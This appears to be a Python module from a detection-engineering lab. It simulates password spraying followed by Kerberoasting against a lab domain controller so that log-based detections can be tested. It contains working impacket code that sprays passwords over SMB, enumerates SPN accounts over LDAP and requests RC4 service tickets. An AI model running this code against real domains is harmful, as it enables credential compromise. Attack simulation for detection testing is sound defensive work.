"""Windows/AD scenario: password spraying (T1110.003) -> Kerberoasting (T1558.003).

Expected logs on DC01: 4625 (failed NTLM logons, many users, one source) and 4624 for the hit during spraying;
4768 + 4769 with ticket encryption 0x17 (RC4) for each SPN during Kerberoasting (REPORT_411_HAMZA.md table).
The tickets are only requested, never cracked: cracking is offline and leaves no log, so it adds nothing to O-03.
"""

import time

from ..config import LabConfig, check_target
from ..runlog import Run

SPN_FILTER = "(&(objectCategory=person)(objectClass=user)(servicePrincipalName=*))"


def _smb_login(cfg: LabConfig, user: str, password: str) -> bool:
    from impacket.smbconnection import SessionError, SMBConnection

    conn = SMBConnection(check_target(cfg.dc_ip), cfg.dc_ip, sess_port=445, timeout=10)
    try:
        conn.login(user, password, cfg.netbios)
        return True
    except SessionError:
        return False
    finally:
        conn.close()


def spray(cfg: LabConfig, candidates: list[str], delay: float = 1.0) -> tuple[str, str] | None:
    """One password against every user, then the next password (spraying, not brute force). Returns the first hit."""
    hit = None
    for password in candidates:
        for user in cfg.spray_users:
            if _smb_login(cfg, user, password):
                print(f"    spray hit: {user}")
                hit = hit or (user, password)
            time.sleep(delay)
        if hit:
            return hit
    return hit


def find_spns(cfg: LabConfig, user: str, password: str) -> list[tuple[str, str]]:
    """LDAP search for user accounts with an SPN, as GetUserSPNs does. Returns (sAMAccountName, SPN) pairs."""
    from impacket.ldap import ldap, ldapasn1

    base = ",".join(f"dc={part}" for part in cfg.domain.split("."))
    conn = ldap.LDAPConnection(f"ldap://{check_target(cfg.dc_ip)}", base, cfg.dc_ip)
    conn.login(user, password, cfg.netbios)
    found = []
    for item in conn.search(searchFilter=SPN_FILTER, attributes=["sAMAccountName", "servicePrincipalName"]):
        if not isinstance(item, ldapasn1.SearchResultEntry):
            continue
        attrs = {str(a["type"]): [str(v) for v in a["vals"]] for a in item["attributes"]}
        for spn in attrs.get("servicePrincipalName", []):
            found.append((attrs["sAMAccountName"][0], spn))
    conn.close()
    return found


def request_tickets(cfg: LabConfig, user: str, password: str, spns: list[tuple[str, str]]) -> int:
    """TGT for the sprayed user, then one RC4 service ticket per SPN (the 0x17 downgrade WIN-KERB-001 detects)."""
    from impacket.krb5 import constants
    from impacket.krb5.kerberosv5 import getKerberosTGT
    from impacket.krb5.types import Principal

    from ..kerberoast import request_rc4_tgs, ticket_etype

    realm = cfg.domain.upper()
    client = Principal(user, type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    kdc = check_target(cfg.dc_ip)
    tgt, cipher, _, session_key = getKerberosTGT(client, password, realm, "", "", kdcHost=kdc)
    count = 0
    # One ticket per SPN, requesting RC4 only. krbtgt is skipped (its ticket is sealed with the krbtgt key and
    # is not a Kerberoasting target). The issued etype is checked: a modern KDC gives AES whenever the request
    # allows it, so a non-RC4 ticket here means the request was not RC4-only or the account has RC4 disabled.
    for account, spn in spns:
        if account.lower() == "krbtgt":
            continue
        tgs = request_rc4_tgs(spn, cfg.domain, kdc, tgt, cipher, session_key)
        etype = ticket_etype(tgs)
        if etype != 23:
            print(f"    WARNING {account}: ticket is etype {etype:#x}, not RC4 (0x17) -- detection may not fire")
        count += 1
        time.sleep(0.5)
    return count


def run_attack(cfg: LabConfig, run: Run, secrets: dict) -> None:
    candidates = list(cfg.spray_candidates) + [secrets["helpdesk_password"]]
    with run.stage("password_spraying", "T1110.003"):
        hit = spray(cfg, candidates, delay=cfg.spray_delay)
    if not hit:
        raise RuntimeError("spraying found no password (check helpdesk01's password)")
    with run.stage("kerberoasting", "T1558.003"):
        spns = find_spns(cfg, *hit)
        print(f"    SPN accounts: {sorted({a for a, _ in spns})}")
        tickets = request_tickets(cfg, *hit, spns)
        print(f"    service tickets requested: {tickets}")


def run_benign(cfg: LabConfig, secrets: dict, until: float) -> None:
    """Normal staff activity: correct logons and a share list every 20-60 s, and a rare single typo."""
    import random

    from impacket.smbconnection import SMBConnection

    users = [u for u in cfg.spray_users if u != "helpdesk01"]
    rng = random.Random()  # noqa: S311  (timing jitter, not security)
    while time.time() < until:
        user = rng.choice(users)
        conn = SMBConnection(check_target(cfg.dc_ip), cfg.dc_ip, sess_port=445, timeout=10)
        try:
            conn.login(user, secrets["staff_password"], cfg.netbios)
            conn.listShares()
        except Exception as err:  # noqa: BLE001  (benign traffic must not stop the loop)
            print(f"    benign logon {user} failed: {err}")
        finally:
            conn.close()
        if rng.random() < 0.1:   # an occasional typo, as real users make (1 failure, not a spray)
            _smb_login(cfg, user, "wrong-" + str(rng.randint(1, 99)))
        time.sleep(rng.uniform(20, 60))


def reset(cfg: LabConfig, secrets: dict) -> None:
    """Nothing to undo: lockout is off on the lab domain (02_dc_populate.ps1) and tickets expire by themselves."""
